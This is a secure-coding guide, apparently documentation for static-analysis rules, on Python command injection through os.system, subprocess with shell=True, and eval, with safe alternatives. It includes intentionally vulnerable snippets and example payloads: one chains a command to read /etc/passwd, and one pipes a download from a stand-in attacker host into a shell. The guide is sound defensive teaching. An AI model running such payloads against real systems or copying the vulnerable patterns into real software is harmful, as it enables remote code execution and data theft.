# Command Injection (CWE-78 / CWE-95)

## What it is

Command injection occurs when user-controlled data is incorporated into an OS
command or evaluated as executable code. The attacker can append shell
metacharacters (`;`, `|`, `$()`, `&&`) or supply arbitrary Python expressions
to run arbitrary code with the process's privileges.

**CWE-78** — OS command injection via shell interpreters  
**CWE-95** — Code injection via `eval()` and similar constructs

---

## Vulnerability classes covered

### 1. `os.system` / `os.popen` (`command-injection-os-system`)

```python
# VULNERABLE — host is attacker-controlled
host = request.args.get("host")
os.system("ping -c 1 " + host)
# Payload: 127.0.0.1; cat /etc/passwd
```

Both functions pass their argument directly to `/bin/sh -c`. A semicolon or
pipe in the input adds a second command that runs with full server privileges.

### 2. `subprocess` with `shell=True` (`command-injection-subprocess-shell`)

```python
# VULNERABLE
script = request.json.get("script")
subprocess.run(script, shell=True)
```

When `shell=True`, Python forwards the entire string to the shell interpreter.
Even with `subprocess` you lose all injection protection the moment
`shell=True` appears.

### 3. `eval()` on user input (`command-injection-eval`)

```python
# VULNERABLE — evaluates arbitrary Python
expr = request.args.get("expr")
result = eval(expr)
# Payload: __import__('os').system('curl attacker.com | sh')
```

`eval()` executes any Python expression. An attacker can import modules,
spawn processes, or exfiltrate environment variables.

---

## Safe alternatives

| Dangerous | Safe |
|-----------|------|
| `os.system("ping " + host)` | `subprocess.run(["ping", "-c", "1", host])` |
| `subprocess.run(cmd, shell=True)` | `subprocess.run(["program", arg1, arg2])` |
| `eval(user_input)` | `ast.literal_eval(user_input)` (data literals only) |

Key principles:
- **Never pass user input through a shell.** Use `subprocess` with a list of
  arguments so each arg is treated as data, not parsed by the shell.
- **Avoid `eval` entirely** for anything that isn't a trusted, statically-known
  string. If you need to parse Python literals (e.g. `"[1, 2, 3]"`), use
  `ast.literal_eval()`.
- **Principle of least privilege.** Even with injection prevented, run web
  processes as a low-privilege user so the blast radius of any bypass is limited.

---

## How the rules catch this

**`command-injection-os-system`** matches `os.system($CMD)` and `os.popen($CMD)`
where `$CMD` is not a string literal, flagging every dynamic shell invocation.

**`command-injection-subprocess-shell`** matches any `subprocess.*` call that
includes `shell=True`, regardless of the argument type, because even a hardcoded
string with `shell=True` is a latent hazard as the code evolves.

**`command-injection-eval`** matches `eval($CODE)` where `$CODE` is not a
string literal, catching both direct user-input evals and eval of a variable
that may be tainted.

---

## References

- [OWASP Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
- [Python docs — subprocess security](https://docs.python.org/3/library/subprocess.html#security-considerations)
- [CWE-78](https://cwe.mitre.org/data/definitions/78.html)
- [CWE-95](https://cwe.mitre.org/data/definitions/95.html)
